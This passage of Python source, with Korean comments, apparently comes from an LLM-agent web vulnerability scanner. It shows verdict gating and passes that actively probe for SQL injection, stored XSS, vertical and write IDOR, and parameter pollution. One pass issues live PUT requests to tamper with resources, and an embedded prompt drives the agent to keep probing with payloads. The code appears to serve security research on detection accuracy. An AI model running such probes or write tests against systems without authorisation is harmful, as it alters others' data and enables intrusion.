            if jv.get("vulnerable") and confirm_state["hit"] is None:
                confirm_state["hit"] = jv
            if verbose:
                print(f"      [confirm#{confirm_state['calls']}] "
                      f"{'취약' if jv.get('vulnerable') else '아님'} ({jv.get('signal', '')})")
            return {"vulnerable": bool(jv.get("vulnerable")),
                    "signal": jv.get("signal", ""),
                    "reason": (jv.get("reason") or "")[:160]}
        prompt = prompt + (
            "\n\n[확정 방식 — 중요] 너는 스스로 '취약'을 선언하지 않는다. 관측 도구로 증거를 모은 뒤 "
            "**confirm** 도구를 호출해 결정론 판정을 받아라. confirm 이 vulnerable=false 면 다른 "
            "페이로드/각도로 더 프로브하고 confirm 을 다시 호출하라. **confirm 이 vulnerable=true 를 "
            "반환해야만 확정**이며 그러면 종료하라. 더 볼 게 없으면 그냥 종료하라(conclude 없음).")

    agent = Agent(_mk_llm(model), raw_reg, system_prompt=prompt,
                  max_steps=max_steps, time_limit_s=time_limit_s, verbose=False)
    try:
        agent.run(goal)
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [{vuln} dig 중단] {str(exc)[:80]}")
    if _AGENT_CONFIRM:
        # 최종 판정 = LLM 이 confirm 으로 받은 결과(load-bearing). confirm 미호출·전부 음성이면 미확정
        # (=finding 없음) → 'LLM 이 도구를 호출해 확정했는가'를 정직하게 측정한다.
        hit = confirm_state["hit"]
        if hit:
            verdict.update(vulnerable=True, signal=hit.get("signal", ""),
                           reason=hit.get("reason", ""),
                           source="agent-confirm:" + (hit.get("source") or ""),
                           bool_pair=hit.get("bool_pair"))
        else:
            verdict.update(vulnerable=False, signal="",
                           reason=f"confirm {confirm_state['calls']}회 호출, 확정 신호 없음",
                           source="agent-confirm(no-hit)")
        verdict["confirm_calls"] = confirm_state["calls"]
    else:
        # 판정층(arm): 기본 atom(결정론 치트·0FP 기준). 실험 arm 은 같은 sink 를 LLM 검증에 넘김
        # (llm/llm_verify/llm_scaffold). set_judge_mode 로 전환. 7b conclude 는 llm_said 로 전달.
        llm_said = {"vulnerable": verdict.get("vulnerable"), "signal": verdict.get("signal"),
                    "reason": verdict.get("reason")}
        jv = _judge_verdict(vuln, sink, raw_reg, model, llm_said, verbose)
        verdict.update(vulnerable=jv["vulnerable"], signal=jv["signal"],
                       reason=jv["reason"], source=jv["source"],
                       bool_pair=jv.get("bool_pair"))
    verdict["_sink"] = sink                          # 교차전파용 전체 관측
    verdict["observations"] = sink[-5:]
    return verdict


def _run_expert(vuln: str, det_findings_fn, raw_reg: ToolRegistry, dig_prompt: str,
                dig_goal: str, url: str, method: str, param: str, model: str,
                max_steps: int, dig_quota: list, verbose: bool,
                use_detector: bool = True, raw_prompt: str | None = None,
                kind: str = "") -> list[Finding]:
    """탐지기 모드: 탐지기 먼저(결정론) → 양성 확정, 음성이면 near-miss 기록 후 드롭.
    (구 동작: 음성→7b 적응 dig. **DIG 폴백 은퇴** 2026-11-19: dig_quota=0 이라 적응 dig 경로는
     더 비활성. 기본/llm-probe 모드에선 애초에 도달 못 했고(死문자), 값도 llm-probe·표준배터리에 흡수됨.)
    날것 모드(use_detector=False): 탐지기 없이 시드+강한규칙으로 7b 가 모든 엔드포인트 직접 판정(완결성).
    scaffold-only(_SCAFFOLD_ONLY): 탐지기 없이 증거카드+N=3 투표(scaffold)로 1차 판정. SQLi/XSS 만
      (IDOR 는 교차접근=사실 판정이라 scaffold 무의미 → 아래 결정론 경로 유지).
    LLM-probe(_LLM_PROBE): 고정 배터리(_SEED_PROBES)도 없이 LLM 이 프로브를 전부 스스로 생성
      (seed=False) → sink → 코드 백스톱(_judge_verdict)이 판정. "배터리 없이 코드 판정 유지".
      IDOR 도 포함 — LLM 이 http_as 4계정을 스스로 관측, 판정은 atom(교차접근 가드, 가드 증거
      부재 시 보수적 미확정). 단 '권한없음'은 정책이라 응답에 없어 **고전 read-IDOR 부분집합만**
      확정 가능(정책/관계 의존 IDOR 은 어느 모드로도 결정론 확정 불가 — 근본 상한).
    """
    if _LLM_PROBE or _AGENT_CONFIRM:
        # IDOR 은 '교차접근=정형 비교'라 probe 창의성이 의미 없고 **정형 4계정 증거**가 전부다.
        # llm_probe(seed=False)로 7b 가 http_as 4계정을 스스로 관측하게 두면 가드 계정(anon/owner)을
        # 빠뜨려 증거카드가 불완전→투표 FP. 그래서 idor 은 llm_probe 에서도 고정 배터리(seed=True)로
        # 완전한 증거를 깔고 판정(_judge_verdict idor atom-게이트+scaffold)에 넘긴다. XSS/SQLi 는
        # payload 창의성이 있어 seed=False 유지. _AGENT_CONFIRM 이면 _dig_expert 가 confirm 툴을
        # 얹어 LLM 이 ground-truth 를 호출해 판정을 운전한다(프로빙 규칙은 동일).
        seed_mode = (vuln == "idor")
        v = _dig_expert(vuln, raw_reg, _EXPLORE_PROMPT.get(vuln, dig_prompt), dig_goal,
                        model, _LLM_PROBE_STEPS, verbose, seed=seed_mode,
                        time_limit_s=_LLM_PROBE_TIME_S)
        if verbose:
            _lbl = "agent-confirm" if _AGENT_CONFIRM else "LLM-probe"
            print(f"    [{_lbl}] 판정: {'취약' if v['vulnerable'] else '아님'} "
                  f"({v.get('signal', '')}) [{v.get('source', '')}]")
        if v["vulnerable"]:
            return [_llm_finding(vuln, url, method, param, v, kind)]
        _record_near_miss(vuln, v, url, method, param, model, verbose)
        return []
    if _SCAFFOLD_ONLY and _JUDGE_MODE != "atom" and vuln != "idor":
        jv = _llm_rejudge_positive(vuln, raw_reg, model, verbose, default_on_empty=False)
        if verbose:
            print(f"    [scaffold-only] 판정: {'취약' if jv.get('vulnerable') else '아님'} "
                  f"({jv.get('signal', '')}) [{jv.get('source', '')}]")
        if jv.get("vulnerable"):
            return [_llm_finding(vuln, url, method, param, jv, kind)]
        _record_near_miss(vuln, jv, url, method, param, model, verbose)
        return []
    if not use_detector:
        v = _dig_expert(vuln, raw_reg, raw_prompt or dig_prompt, dig_goal,
                        model, max_steps, verbose, seed=True)
        if verbose:
            print(f"    판정: {'취약' if v['vulnerable'] else '아님'} ({v.get('signal')})")
        if v["vulnerable"]:
            return [_llm_finding(vuln, url, method, param, v, kind)]
        _record_near_miss(vuln, v, url, method, param, model, verbose)
        return []
    try:
        det = det_findings_fn() or []
    except Exception as exc:  # noqa: BLE001
        det = []
        if verbose:
            print(f"    [{vuln} scan 오류] {str(exc)[:80]}")
    if det:
        if _JUDGE_POSITIVES and _JUDGE_MODE != "atom":   # 연구: 양성도 LLM 재판정
            jv = _llm_rejudge_positive(vuln, raw_reg, model, verbose)
            if not jv.get("vulnerable"):
                if verbose:
                    print(f"    탐지기 양성({det[0].signal})이지만 LLM 재판정=아님 → 드롭 [{jv['source']}]")
                return []                            # LLM 오음성(측정 대상)
            if verbose:
                print(f"    탐지기 양성 + LLM 재판정 유지 ({det[0].signal}) [{jv['source']}]")
            return det
        if verbose:
            print(f"    탐지기 양성 → 확정 ({det[0].signal})")
        return det                                   # 결정론 확정, 7b 생략(비용↓)
    if dig_quota[0] <= 0:
        if verbose:
            print("    탐지기 음성 (7b dig 예산 소진 — 생략)")
        return []
    dig_quota[0] -= 1
    if verbose:
        print("    탐지기 음성 → 7b 적응 탐색...")
    v = _dig_expert(vuln, raw_reg, dig_prompt, dig_goal, model, max_steps, verbose, seed=True)
    if verbose:
        print(f"    적응 판정: {'취약' if v['vulnerable'] else '아님'} ({v.get('signal')})")
    if v["vulnerable"]:
        return [_llm_finding(vuln, url, method, param, v, kind)]
    _record_near_miss(vuln, v, url, method, param, model, verbose)
    return []


def _run_single_agent_injection(t: Any, raw: ToolRegistry, goal: str,
                                model: str, verbose: bool) -> list[Finding]:
    """A-아블레이션: 단일 제너럴리스트가 SQLi·XSS 를 한 세션에서 조사 → 같은 sink 를 코드 오라클이
    양 클래스 각각 판정. 판정 경로(_judge_verdict llm_scaffold)·오라클·증거카드는 전문가 경로와
    **완전히 동일** — 유일 변수는 '역할 특화(전문가 2) vs 제너럴리스트(1)'. (orchestrated 전용.)"""
    # 에이전트 1회 실행: _dig_expert 가 제너럴리스트 프롬프트+병합툴로 탐색하며 lead 클래스를 판정하고
    # sink 수집 → 같은 sink 를 other 클래스 코드 오라클이 판정. lead 는 _SINGLE_AGENT_LEAD(대칭성 토글):
    # "sqli"(기본)=현행, "xss"=거울상. goal 은 양 클래스를 동일하게 명시(불변) — 유일 변수는 전담 궤적 앵커.
    lead = _SINGLE_AGENT_LEAD if _SINGLE_AGENT_LEAD in ("sqli", "xss") else "sqli"
    other = "xss" if lead == "sqli" else "sqli"
    v_lead = _dig_expert(lead, raw, _GENERALIST_EXPLORE, goal, model,
                         _LLM_PROBE_STEPS, verbose, seed=False, time_limit_s=_LLM_PROBE_TIME_S)
    sink = v_lead.get("_sink", []) or []
    v_other = _judge_verdict(other, sink, raw, model, {}, verbose)  # 같은 sink → 동일 코드 오라클
    verdicts = {lead: v_lead, other: v_other}
    v_sqli, v_xss = verdicts["sqli"], verdicts["xss"]
    out: list[Finding] = []
    if v_sqli.get("vulnerable"):
        out.append(_llm_finding("sqli", t.url, _target_method(t), t.param, v_sqli,
                                getattr(t, "kind", "")))
    if v_xss.get("vulnerable"):
        out.append(_llm_finding("xss", t.url, _target_method(t), t.param, v_xss,
                                getattr(t, "kind", "")))
    if verbose:
        print(f"    [단일에이전트:{lead}우선] {t.url} [{t.param}] → "
              f"sqli={'취약' if v_sqli.get('vulnerable') else '-'} "
              f"xss={'취약' if v_xss.get('vulnerable') else '-'}")
    return out


# step-2(아키텍처 통일): 흐름 기반 패스(입력점에 안 묶이는 IDOR 서브타입 + 저장형XSS)의 결정론
# 탐지기 양성을 입력점 expert 와 **동일한 단일 verdict 게이트**로 통과시킨다. 탐지기 자체가 0-FP
# 오라클이므로 판정은 그대로 보존하고, (1) error/near-miss/빈 신호 배제를 한 곳으로 중앙화(범용
# 필터 — 성장형 allowlist 가 아니라 '비양성 제거'), (2) _AGENT_CONFIRM 이면 flow-oracle 확정으로
# 회계·마커([flow-confirm#N])를 남겨 load-bearing 측정이 IDOR/흐름 패스까지 덮게 한다(입력점
# LLM-confirm 과 구분되는 결정론 바닥으로 정직히 태깅).
_FLOW_CONFIRM = {"calls": 0}


_ECHO_ONLY_SIGNALS = {"body-idor-echo"}   # 읽기-확인 없는 응답 에코(약신호) — 확정 금지


def _gate_flow_findings(vuln: str, findings: list, verbose: bool) -> list:
    """흐름 패스 탐지기 양성 → 단일 verdict 게이트. 판정 보존(탐지기=0-FP 오라클), 비양성만 배제."""
    gated: list = []
    for f in findings or []:
        sig = (getattr(f, "signal", "") or "")
        if not sig or sig in ("error", "near-miss"):
            continue                              # 비양성(쓰기/프로브 실패·의심 near-miss) 범용 배제
        if sig in _ECHO_ONLY_SIGNALS:
            # 응답 에코만 본 약신호: 수정 API 는 보낸 값을 늘 되돌려 주므로 에코는 '저장됐다'의 증거가
            # 아니다(Juice PUT /api/BasketItems/{id} quantity 가 모든 arm·모델에서 FP, 2026-12-20).
            # 읽기-확인(read-back)이 없으면 확정하지 않고 near-miss(검토 필요)로 내린다.
            _NEAR_MISSES.append(_near_miss_finding(
                getattr(f, "vuln_type", vuln), f.location.get("url", ""),
                f.location.get("method", ""), f.location.get("param", ""), "echo-unverified",
                "응답 에코만 관측(읽기-확인 없음) — 저장/소유자 변경 미확정, 검토 필요"))
            if verbose:
                print(f"    [흐름 게이트] {sig} → near-miss(읽기-확인 없는 에코)")
            continue
        gated.append(f)
        if _AGENT_CONFIRM:
            _FLOW_CONFIRM["calls"] += 1
            if verbose:
                print(f"      [flow-confirm#{_FLOW_CONFIRM['calls']}] 취약 ({sig}) "
                      f"[flow-oracle:{getattr(f, 'vuln_type', vuln)}]")
    return gated


def _body_idor_pass(profile: Any, base_url: str, auth: list, verbose: bool,
                    spec_owners: list | None = None) -> list[Finding]:
    """흐름 기반 body-IDOR(Forged Review 등) — 입력점에 안 묶이므로 별도 1패스로 보장(#6).

    seed→forge→readback 자율 발견. 결정론 BodyIDORDetector 가 확정한다.
    """
    out: list[Finding] = []
    try:
        from ..detectors.body_idor import BodyIDORDetector
        from ..recon.write_surface import build_body_idor_targets
        targets = build_body_idor_targets(profile, base_url, auth, spec_owners=spec_owners)
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [body-IDOR 구성 오류] {str(exc)[:80]}")
        return out
    det = BodyIDORDetector(timeout=10.0)
    for t in targets:
        try:
            out.extend(det.run(None, t))
        except Exception:  # noqa: BLE001
            pass
    return _gate_flow_findings("idor", out, verbose)


def _stored_xss_pass(profile: Any, base_url: str, session: Any, auth: list,
                     verbose: bool, content_fields: list | None = None) -> list[Finding]:
    """저장형 XSS(쓰기지점→조회뷰 실행) — 입력점에 안 묶이는 흐름 공격면 별도 1패스.

    오라클(StoredXSSDetector)은 이미 0-FP(write→read-back→브라우저 실행)인데 그간 agent
    경로에 **배선 안 돼 통째로 미탐**이었다(다양성 천장의 실체). 여기서 쓰기표면 타깃을 구성해
    확정한다. 인증 헤더를 실어 '저장이 실제로 일어나게' 하고, content_fields(LLM 추론·코드검증)로
    쓰기 필드를 앱적응적으로 넓힌다. 브라우저(session) 필요.
    """
    out: list[Finding] = []
    if session is None:
        return out
    try:
        from ..detectors.stored_xss import StoredXSSDetector
        from ..recon.write_surface import (build_header_stored_xss_targets,
                                           build_stored_xss_targets)
        hdr = dict(getattr(auth[0], "headers", {}) or {}) if auth else {}
        targets = build_stored_xss_targets(profile, base_url, auth_headers=hdr,
                                           content_fields=content_fields)
        # 헤더 저장형(R6 류: True-Client-IP→lastLoginIp 렌더) 자동 타깃 추가 — 쓰기=헤더,
        # 렌더=다른 뷰의 크로스-서피스 저장형. 자율 발견(spec 불필요). 확정은 실행 오라클(0-FP).
        targets += build_header_stored_xss_targets(profile, base_url, auth_headers=hdr)
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [저장형XSS 구성 오류] {str(exc)[:80]}")
        return out
    if verbose:
        print(f"    [저장형XSS] 쓰기표면 타깃 {len(targets)}개 검사 "
              f"(content_fields={(content_fields or [])[:5]})")
    det = StoredXSSDetector(settle=0.6)
    for t in targets:
        try:
            for f in det.run(session, t):
                if f.signal != "error":          # 0-FP: 실행/파싱 실측만(error=쓰기/프로브 실패)
                    out.append(f)
                    if verbose:
                        print(f"    [저장형XSS] 취약 ({f.signal}) write={getattr(t,'write_param','')}")
        except Exception:  # noqa: BLE001
            pass
    return _gate_flow_findings("xss", out, verbose)


def _vertical_candidates(profile: Any, base_url: str) -> list[str]:
    """수직 IDOR 후보 = 관측된 GET API 엔드포인트(정적 자원 제외, path 기준 중복 제거).

    권한 전용 리소스(관리자 전용 컬렉션/설정/타사용자 데이터)는 대개 GET API 다. 쿼리/프래그먼트
    는 떼고 path 그대로 요청(관측값 기반, 앱별 하드코딩 없음)."""
    out: list[str] = []
    seen: set = set()
    _STATIC = (".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
               ".woff", ".woff2", ".ttf", ".map", ".json.map")
    try:
        eps = profile.network.api_endpoints()
    except Exception:  # noqa: BLE001
        eps = []
    for ep in eps:
        if (ep.get("method") or "GET").upper() != "GET":
            continue
        path = ep.get("path") or ""
        if not path or path.lower().endswith(_STATIC):
            continue
        url = _abs(base_url, path)
        key = urlsplit(url)._replace(query="", fragment="").geturl()
        if key in seen:
            continue
        seen.add(key)
        out.append(key)
    return out[:40]   # 비용 상한(각 후보당 최대 3요청)


def _vertical_idor_check(anon: dict, admin: dict, attacker: dict) -> tuple[str, str]:
    """수직 IDOR(권한상승) 원자 판정 — 호출부가 anon∈{401,403}·admin==200 을 이미 보장.

    저권한 사용자(attacker)가 **200** 이고 응답 본문이 admin 과 **거의 동일**(권한 데이터 획득)해야
    확정. attacker 가 401/403 이면 정상 접근통제(음성). 길이 유사는 '저권한이 자기 스코프가 아니라
    admin 과 같은 특권 데이터를 받았다'는 신호(스코프별 응답이면 길이가 달라짐 → 음성).
    """
    if attacker.get("status") != 200:
        return "", ""                       # 저권한 거부됨 → 정상 접근통제
    la, ld = admin.get("length", 0), attacker.get("length", 0)
    if la < 50:
        return "", ""                       # 본문이 사소 → 에러/빈응답 매칭 방지
    tol = max(60, int(la * 0.10))           # admin 대비 10%(최소 60B) 이내 = 동일 특권 데이터
    if abs(la - ld) <= tol:
        return "vertical-idor", (f"anon {anon.get('status')}(보호)·admin 200(권한리소스)인데 "
                                 f"저권한 사용자 200·본문 admin 과 유사(len {ld}~{la}) → 권한상승")
    return "", ""


def _vertical_idor_pass(profile: Any, base_url: str, auth: list, admin: Any,
                        verbose: bool, admin_urls: list | None = None) -> list[Finding]:
    """수직 IDOR(권한상승) — admin 계정을 '권한 오라클'로 써서 저권한 사용자의 권한 전용 리소스 접근 탐지.

    앱별 관리자 엔드포인트를 하드코딩하지 않는다: 각 GET 엔드포인트에 anon·admin 을 보내
    'anon 거부(401/403) + admin 허용(200)' = 권한 전용 리소스를 **발견**하고, 그 리소스를
    저권한 사용자(attacker=auth[0])로 요청해 200+본문 유사면 권한상승으로 확정(결정론 atom).

    admin_urls: 관리자 인증 recon 관측 GET(호출측에서 1회 계산해 공유). None 이면 여기서 계산."""
    out: list[Finding] = []
    if admin is None or not auth:
        return out
    attacker = auth[0]

    def _probe(url: str, ctx: Any) -> dict | None:
        hdr = dict(getattr(ctx, "headers", {}) or {}) if ctx is not None else {}
        try:
            r = requests.get(url, headers=hdr, timeout=10)
        except Exception:  # noqa: BLE001
            return None
        return {"status": r.status_code, "length": len(r.text)}

    # 후보 = 익명 관측 GET(_vertical_candidates) ∪ 관리자 인증 재크롤 관측 GET(admin recon).
    # 익명 크롤은 보호 라우트/관리자 네비를 못 밟아 admin 전용 엔드포인트를 관측 못 한다 →
    # 관리자 토큰을 주입해 재크롤하면 관리자 UI 가 발사하는 XHR 로 그 표면이 드러난다(범용).
    cands = list(_vertical_candidates(profile, base_url))
    anon_set = set(cands)
    for url in (admin_urls or []):
        if url not in anon_set:   # admin recon 은 이미 정규화(query/fragment 제거). 중복만 제거.
            cands.append(url)
            anon_set.add(url)
    cands = cands[:60]
    if verbose:
        print(f"    [수직IDOR] 권한 전용 리소스 후보 {len(cands)}개 검사 (admin={getattr(admin,'email','')})")
    seen: set = set()
    for url in cands:
        if url in seen:
            continue
        seen.add(url)
        an = _probe(url, None)
        if an is None or an["status"] not in (401, 403):
            continue                        # 공개/비보호 → 권한 전용 아님
        ad = _probe(url, admin)
        if ad is None or ad["status"] != 200:
            continue                        # admin 도 못 봄 → 권한 리소스 아님
        at = _probe(url, attacker)
        if at is None:
            continue
        sig, reason = _vertical_idor_check(an, ad, at)
        if sig:
            if verbose:
                print(f"    [수직IDOR] 취약 ({sig}) {url}")
            out.append(_idor_finding(url, "GET", "", {
                "vulnerable": True, "signal": sig, "reason": reason, "source": "atom"},
                attacker, reason))
    return _gate_flow_findings("idor", out, verbose)


_OBJ_SEG_RE = re.compile(r"^(\d+|[0-9a-fA-F]{8}-[0-9a-fA-F-]{20,}|[0-9a-fA-F]{16,})$")


def _endpoint_template(url: str) -> str:
    """구체 객체 URL → 엔드포인트 템플릿(끝 객체 세그먼트를 {id}로). 같은 근본 결함(엔드포인트)의
    서로 다른 객체(/Products/1, /52 …)를 한 결함으로 접기 위함 — '챌린지≠취약점' 원칙을 출력에도."""
    p = urlsplit(url)
    segs = p.path.rstrip("/").split("/")
    if segs and _OBJ_SEG_RE.match(segs[-1]):
        segs[-1] = "{id}"
    return urlunsplit((p.scheme, p.netloc, "/".join(segs), "", ""))


def _vertical_write_candidates(profile: Any, base_url: str, admin_urls: list | None) -> list[str]:
    """수직 '쓰기' 후보 = 구체적 객체 URL(관측 GET 중 끝 세그먼트가 id) + path_id 템플릿(프로브 id).

    쓰기(PUT)의 권한검사 누락을 보려면 '단일 객체' URL 이 필요하다. 컬렉션(/api/Users)이 아니라
    /x/{id} 형태를 고른다. 앱별 경로 하드코딩 없음 — 관측/템플릿에서 발현."""
    out: list[str] = []
    seen: set = set()

    def _add(url: str) -> None:
        key = urlsplit(url)._replace(query="", fragment="").geturl()
        if key not in seen:
            seen.add(key)
            out.append(key)

    observed = list(admin_urls or []) + _vertical_candidates(profile, base_url)
    for url in observed:
        seg = urlsplit(url).path.rstrip("/").split("/")[-1]
        if _OBJ_SEG_RE.match(seg):
            _add(url)
    # path_id 템플릿(/x/{id})을 프로브 id '1'로 채운다(보편적 첫 id — 앱별 값 아님)
    for ip in getattr(profile, "input_points", []) or []:
        if getattr(ip, "kind", "") == "path_id" and "/{id}" in (getattr(ip, "location", "") or ""):
            _add(_abs(base_url, ip.location.replace("{id}", "1")))
    return out[:30]


def _writeback_verdict(anon_persisted: bool, attacker_persisted: bool) -> str:
    """무단 쓰기 원자 판정 — 리드백 persistence 기반(상태코드 아님).

    anon 이 공개 자원을 **실제로 변경**(센티넬이 리드백에 반영)하면 가장 심각한 missing-auth
    (unauth-write). anon 은 막혔으나 저권한이 변경하면 권한상승 쓰기(vertical-write-idor).
    상태 200 ≠ 실제 쓰기(no-op 가능) → persistence 로만 확정(0-FP)."""
    if anon_persisted:
        return "unauth-write"
    if attacker_persisted:
        return "vertical-write-idor"
    return ""


def _vertical_write_pass(profile: Any, base_url: str, auth: list, admin: Any,
                         admin_urls: list | None, verbose: bool) -> list[Finding]:
    """무단/수직 쓰기 IDOR(Product Tampering 류) — **공개 공유 자원**에 권한 없이 쓰는지.

    오라클(결정론·안전): 공개(anon 읽기 가능) 기존 객체의 문자열 필드에 **고유 센티넬을 써** 보고,
    리드백에 반영되면(=실제 persist) 무단 쓰기 확정 → **즉시 원복**(센티넬 제거). 상태코드가 아니라
    '실제 반영'으로 판정해 no-op 200 오탐을 배제. anon 성공=unauth-write(critical), anon 막힘+저권한
    성공=vertical-write-idor. 범용: 객체/필드/엔드포인트 하드코딩 없음(관측·템플릿·응답에서 발현).

    FP 가드: **anon 이 읽을 수 있는 공개 공유 자원만**(attacker 자기소유 사적 객체 배제 — 그건
    anon 이 못 읽음). 변경 대상은 문자열 필드(append+원복으로 안전), id/타임스탬프 필드 제외."""
    import uuid
    out: list[Finding] = []
    if not auth:
        return out
    attacker = auth[0]
    _OK = (200, 201, 204)
    _SKIP_FIELDS = ("id", "createdat", "updatedat", "deletedat", "slug", "image")

    def _get(url: str, ctx: Any):
        hdr = dict(getattr(ctx, "headers", {}) or {}) if ctx is not None else {}
        try:
            r = requests.get(url, headers=hdr, timeout=10)
            return r.status_code, (r.json() if r.status_code == 200 else None)
        except Exception:  # noqa: BLE001
            return 0, None

    def _obj(js: Any) -> dict | None:
        if isinstance(js, dict):
            inner = js.get("data")
            return inner if isinstance(inner, dict) else js
        return None

    def _put(url: str, ctx: Any, body: dict) -> int:
        hdr = dict(getattr(ctx, "headers", {}) or {}) if ctx is not None else {}
        try:
            return requests.put(url, json=body, headers=hdr, timeout=10).status_code
        except Exception:  # noqa: BLE001
            return 0

    def _persists(url: str, ctx: Any, obj: dict, field: str, sentinel: str) -> bool:
        """센티넬을 field 에 써 보고 리드백에 반영됐는지(실제 persist). 성공·실패 무관 원복."""
        st = _put(url, ctx, {**obj, field: f"{obj.get(field, '')}{sentinel}"})
        if st not in _OK:
            return False
        _s, jb = _get(url, None)
        back = _obj(jb)
        persisted = isinstance(back, dict) and sentinel in str(back.get(field, ""))
        _put(url, ctx, {**obj, field: obj.get(field, "")})   # 원복(센티넬 제거)
        return persisted

    cands = _vertical_write_candidates(profile, base_url, admin_urls)
    if verbose:
        print(f"    [무단쓰기IDOR] 공개 객체 후보 {len(cands)}개 검사 (persistence 오라클)")
    seen: set = set()
    done_tmpl: set = set()          # 이미 확정한 엔드포인트 템플릿(같은 근본 결함 중복 방지)
    for url in cands:
        if url in seen:
            continue
        seen.add(url)
        tmpl = _endpoint_template(url)
        if tmpl in done_tmpl:        # 같은 쓰기 엔드포인트의 다른 객체 = 같은 root → 스킵(프로브도 생략)
            continue
        st, js = _get(url, None)              # **공개 자원만**(anon 읽기 가능) → 사적/소유 객체 배제
        if st != 200:
            continue
        obj = _obj(js)
        if not isinstance(obj, dict):
            continue
        field = next((k for k, v in obj.items()
                      if isinstance(v, str) and v and k.lower() not in _SKIP_FIELDS), None)
        if not field:
            continue                          # 안전하게 쓸 문자열 필드 없음 → 스킵
        sent = "zz" + uuid.uuid4().hex[:10]
        anon_ok = _persists(url, None, obj, field, sent)
        atk_ok = False if anon_ok else _persists(url, attacker, obj, field, sent)
        sig = _writeback_verdict(anon_ok, atk_ok)
        if sig:
            done_tmpl.add(tmpl)      # 이 엔드포인트는 확정 → 다른 객체는 같은 결함이므로 보고 안 함
            who = "anon(미인증)" if sig == "unauth-write" else "저권한 사용자"
            reason = (f"{who} 가 공개 자원(엔드포인트 {tmpl})의 '{field}' 를 변경→리드백 반영(persist) "
                      f"확인 후 원복. 상태코드 아닌 실제 쓰기로 확정 → 쓰기 권한검사 누락(BAC). 예: {url}")
            if verbose:
                print(f"    [무단쓰기IDOR] 취약 ({sig}) PUT {tmpl} (예: {url}) field={field}")
            out.append(_idor_finding(url, "PUT", field, {
                "vulnerable": True, "signal": sig, "reason": reason, "source": "atom"},
                attacker, reason, forged_field=field, anon=(sig == "unauth-write")))
    return _gate_flow_findings("idor", out, verbose)


def _param_pollution_pass(profile: Any, base_url: str, auth: list,
                          verbose: bool) -> list[Finding]:
    """파라미터 오염(HPP) 쓰기 IDOR(Manipulate Basket 류) — '검사=첫값/사용=끝값' 서버에서
    중복 파라미터로 피해자 객체에 쓰는 결함. 확정은 탐지기의 리드백 차등 게이트(0-FP).

    이 역시 오라클은 구현돼 있으나 agent 경로에 배선 안 됐었다. 2계정 필요.
    """
    out: list[Finding] = []
    if len(auth) < 2:
        return out
    try:
        from ..detectors.param_pollution_idor import ParamPollutionIDORDetector
        from ..recon.write_surface import build_param_pollution_targets
        targets = build_param_pollution_targets(profile, base_url, auth)
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [HPP 쓰기IDOR 구성 오류] {str(exc)[:80]}")
        return out
    if verbose:
        print(f"    [HPP 쓰기IDOR] 쓰기표면 타깃 {len(targets)}개 검사")
    det = ParamPollutionIDORDetector(timeout=10.0)
    for t in targets:
        try:
            for f in det.run(None, t):
                if f.signal != "error":
                    out.append(f)
                    if verbose:
                        print(f"    [HPP 쓰기IDOR] 취약 ({f.signal}) write={getattr(t,'write_url','')}")
        except Exception:  # noqa: BLE001
            pass
    return _gate_flow_findings("idor", out, verbose)


def _query_idor_pass(profile: Any, attacker: Any, victim: Any, ref_params: list,
                     model: str, dig_quota: list, verbose: bool) -> list[Finding]:
    """쿼리 기반 IDOR(…?username=victim, …?account=7) — path_id 가정 밖의 객체참조.

    구조분석기가 고른 idor_ref_params 중 '실제 관측된 쿼리키'에만 적용(환각 안전).
    피해자 객체 URL(ref=victim.owned_id)을 공격자/피해자/미인증/공격자자기(owner)로 요청해
    atom(cross-access + anon 공개가드 + own_differs)로 판정. 음성이면 쿼터 내 7b dig.
    라우팅 컨텍스트(page=…)는 원본 페이지 URL에 이미 있으므로 _url_with_param 가 보존한다.
    """
    out: list[Finding] = []
    ref_set = {r.lower() for r in (ref_params or [])}
    if not ref_set:
        return out
    vid = getattr(victim, "owned_id", "") or ""
    aid = getattr(attacker, "owned_id", "") or ""
    if not vid:
        return out
    try:
        pages = list(profile.crawl.pages.values())
    except Exception:  # noqa: BLE001
        pages = []
    seen: set = set()
    for pg in pages:
        matches = [p for p in (pg.param_names or []) if p.lower() in ref_set]
        for pname in matches:
            key = (urlsplit(pg.url).path, pname)
            if key in seen:
                continue
            seen.add(key)
            vurl = _url_with_param(pg.url, pname, vid)
            ourl = _url_with_param(pg.url, pname, aid) if aid else vurl
            if verbose:
                print(f"\n=== [IDOR 쿼리] {key[0]}?{pname}= (victim={vid}) ===")
            # 결정론 바닥: 시드 프로브(attacker/victim/anon/owner) + atom — 7b 불필요
            raw = _idor_raw_tools(vurl, attacker, victim, owner_url=ourl)
            sink: list = []
            for _tn, _ta in _SEED_PROBES["idor"]:
                try:
                    r = raw.call(_tn, _ta)
                    if isinstance(r, dict) and "error" not in r:
                        sink.append({"tool": _tn, **r})
                except Exception:  # noqa: BLE001
                    pass
            sig, reason = _atom_check("idor", sink)
            if sig:
                if verbose:
                    print(f"    판정: 취약 ({sig})")
                out.append(_idor_finding(vurl, "GET", pname, {
                    "vulnerable": True, "signal": sig, "reason": reason, "source": "atom"},
                    attacker, reason))
                continue
            # atom 음성 longtail → scaffold 투표(증거카드+N=3). 시드배터리(_SEED_PROBES["idor"])로
            # attacker/victim/anon/owner 4계정 증거가 이미 완비 → 증거기아 없는 최적 판정 지점.
            # 확정(atom 양성)은 위에서 0FP 로 처리되므로 확정분 불변; 가드 불완전해 atom 이 보수적
            # 미확정한 교차접근 후보만 LLM 투표로 승격(리콜↑). (구 dig_quota 적응경로는 은퇴.)
            veto = _idor_hard_veto(sink)
            if veto:
                if verbose:
                    print(f"    [IDOR 코드 거부권] {veto} → 투표 없이 기각")
                continue
            card = _evidence_card("idor", sink)
            v = _llm_vote("idor", sink, model, _SELF_CONSISTENCY_N, verbose, card=card)
            if v["vulnerable"]:
                if verbose:
                    print(f"    scaffold 판정: 취약 (cross-access) [{v.get('votes')}]")
                out.append(_idor_finding(vurl, "GET", pname, {
                    "vulnerable": True, "signal": v["signal"], "reason": v["reason"],
                    "source": "llm-scaffold(idor-longtail)"}, attacker, v["reason"]))
    return _gate_flow_findings("idor", out, verbose)


def _attach_sqli_exploit(f: Finding, t: Any, session: Any, advisor: Any,
                         poc_fixed: bool, verbose: bool) -> None:
    """SQLi finding 에 완성형 익스플로잇(UNION 추출/인증우회)을 실측 부착.

    멀티에이전트 finding 은 location 에 kind/body_template 이 없으므로 타깃(t)에서 보강한 뒤
